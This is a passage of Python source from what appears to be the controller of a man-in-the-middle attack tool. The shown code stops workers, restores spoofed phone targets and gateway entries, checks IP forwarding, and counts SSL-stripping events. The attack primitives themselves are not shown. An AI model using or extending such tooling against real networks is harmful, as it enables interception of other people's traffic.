        self.reason = f"recovered after: {self.last_failure}"
        self.reporter.event(self.reason, self.state.value)
        self._transition(AttackState.RUNNING, self.reason)
        self._persist()

    # ------------------------------------------------------------------
    # stop / restore
    # ------------------------------------------------------------------
    def _stop(self) -> AttackState:
        if self.state is AttackState.STOPPED:
            return self.state
        if self.state is AttackState.STOPPING:
            return self._finish_cleanup()
        self._transition(AttackState.STOPPING, self.stop_reason or "stop requested")
        self.stop_requested = True

        if self.config.dry_run or not self.supervisor.instances:
            stop = StopResult(
                True, self.supervisor.overlap_detected, (), "no workers running"
            )
        else:
            stop = self.supervisor.stop_all(self.config.limits.shutdown_deadline_s)
            self.reporter.event(
                f"workers stopped: all_stopped={stop.all_stopped} detail={stop.detail}",
                "Stopping",
            )
        return self._finish_cleanup(stop)

    def _finish_cleanup(self, stop: StopResult | None = None) -> AttackState:
        if stop is None:
            stop = StopResult(
                True,
                self.supervisor.overlap_detected,
                (),
                "workers already stopped",
            )
        now = self.clock.now()
        identity_applicable, phones = self._phone_restore_targets()
        report = CleanupReport(
            run_id=self.run_id,
            started_at=self._started_at,
            workers_stopped=stop.all_stopped and not stop.overlapping,
            workers_overlapping=stop.overlapping,
        )
        if self.config.dry_run:
            report.notes.append("dry run: no attack-owned changes were applied")
        else:
            self.journal.restore(
                self.host,
                report,
                now,
                phones=phones,
                identity_applicable=identity_applicable,
                connectivity_probe=identity_applicable,
            )
        report.finished_at = now
        if self.base_snapshot is not None:
            try:
                final_forwarding = self.real_host.get_ipv4_forwarding()
            except Exception:  # noqa: BLE001 - comparison is best effort
                final_forwarding = None
            report.notes.append(
                "pre-attack ipv4_forwarding="
                f"{self.base_snapshot.ipv4_forwarding} post-cleanup={final_forwarding}"
            )
        if self.pinned is not None:
            report.notes.append(f"pinned network {self.pinned.network_id}")
        self.cleanup_report = report
        self._persist(final=True)
        self.reporter.cleanup(report, "Stopping")
        self._release_lock()
        if report.unresolved:
            self.exit_code = 5
        self._transition(
            AttackState.STOPPED,
            "cleanup complete"
            if not report.unresolved
            else "cleanup complete with unresolved items",
        )
        return self.state

    def _phone_restore_targets(
        self,
    ) -> tuple[bool, tuple[tuple[str, str, str, str], ...]]:
        if (
            self.pinned is None
            or self.targets is None
            or not self.targets.current_targets
        ):
            return False, ()
        resolution = self.network_resolver.resolve()
        if (
            not resolution.pinned
            or resolution.snapshot is None
            or not self.pinned.same_context(resolution.snapshot)
        ):
            return False, ()
        phones = tuple(
            (target.ip, target.mac, self.pinned.gateway, self.pinned.interface)
            for target in self.targets.current_targets
        )
        return True, phones

    def _release_lock(self) -> None:
        if self._lock_held:
            try:
                self.lock.release()
            except Exception as exc:  # noqa: BLE001
                self.reporter.warning(f"lock release failed: {exc}")
            self._lock_held = False

    # ------------------------------------------------------------------
    # observations & helpers
    # ------------------------------------------------------------------
    def _ensure_observations(self) -> None:
        if self.pinned is None:
            return
        if not self.observations.own_ips:
            self.observations.own_ips = {self.pinned.address}
        if not self.observations.own_macs:
            self.observations.own_macs = {self.pinned.link_mac}

    def _on_observation(self, observation: PacketObservation) -> None:
        targets = self.targets.current_ips if self.targets else set()
        self.observations.observe(observation, targets)

    def _on_strip(self, event) -> None:
        self.strip_upgrades += 1
        if event.client_ip:
            self.strip_clients.add(event.client_ip)

    def _observe(self, now: float) -> ForwardingVerdict:
        if (
            self.pinned is None
            or self.targets is None
            or not self.targets.current_targets
        ):
            self.target_verdicts = []
            return aggregate_verdicts([])
        self.target_verdicts = [
            self.observations.verdict(now, target.ip, self.pinned.interface)
            for target in self.targets.current_targets
        ]
        return aggregate_verdicts(self.target_verdicts)

    def _transition(self, new_state: AttackState, reason: str) -> None:
        previous = self.state
        self.state = new_state
        self.reason = reason
        self.reporter.transition(previous.value, new_state.value, reason)
        self._persist()

    def _sleep_interval(self) -> float:
        return min(
            self.config.discovery.scan_interval_s,
            self.config.limits.status_interval_s,
            1.0,
        )

    def _persist(self, final: bool = False) -> None:
        state_dir = pathlib.Path(self.config.paths.state_dir)
        payload = self.status().as_dict()
        payload.update(
            {
                "run_id": self.run_id,
                "attack_name": self.config.attack_name,
                "dry_run": self.config.dry_run,
                "started_at": self._started_at,
                "reason": self.reason,
                "last_failure": self.last_failure,
                "recovery_exhausted": self.recovery_exhausted,
                "cleanup": self.cleanup_report.to_dict()
                if self.cleanup_report
                else None,
            }
        )
        try:
            state_dir.mkdir(parents=True, exist_ok=True)
            target = pathlib.Path(self.config.paths.status_path)
            tmp = target.with_suffix(".tmp")
            tmp.write_text(
                json.dumps(payload, indent=2, sort_keys=True), encoding="utf-8"
            )
            os.replace(tmp, target)
            if self.journal.entries or final:
                self.journal.save(self.config.paths.journal_path)
        except OSError as exc:
            if not self._status_error:
                self._status_error = str(exc)
                self.reporter.warning(
                    f"cannot persist attack status: {exc}", self.state.value
                )


def _fmt_age(age: float | None) -> str | None:
    if age is None:
        return None
    return f"{age:.0f}s"
